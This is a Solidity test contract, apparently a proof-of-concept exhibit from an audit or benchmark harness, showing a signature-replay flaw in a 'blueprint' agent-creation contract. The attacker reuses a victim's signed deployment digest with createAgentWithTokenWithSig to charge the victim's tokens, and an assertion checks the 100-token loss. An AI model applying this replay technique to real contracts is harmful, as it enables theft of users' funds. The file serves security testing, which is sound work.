// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L11_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_PK = 0xA11CE;
    bytes32 private constant PID = bytes32(uint256(0x123456789));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);

        _configurePayment();
        _fundAndApprove(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        bytes memory sig = _sign(victim);
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            PID, PROPOSAL, address(0), SERVER_URL, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "victim was not charged via repurposed signature");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, COST * 10);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(address victim) private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        require(vm.addr(VICTIM_PK) == victim, "signer mismatch");
        sig = abi.encodePacked(r, s, v);
    }
}
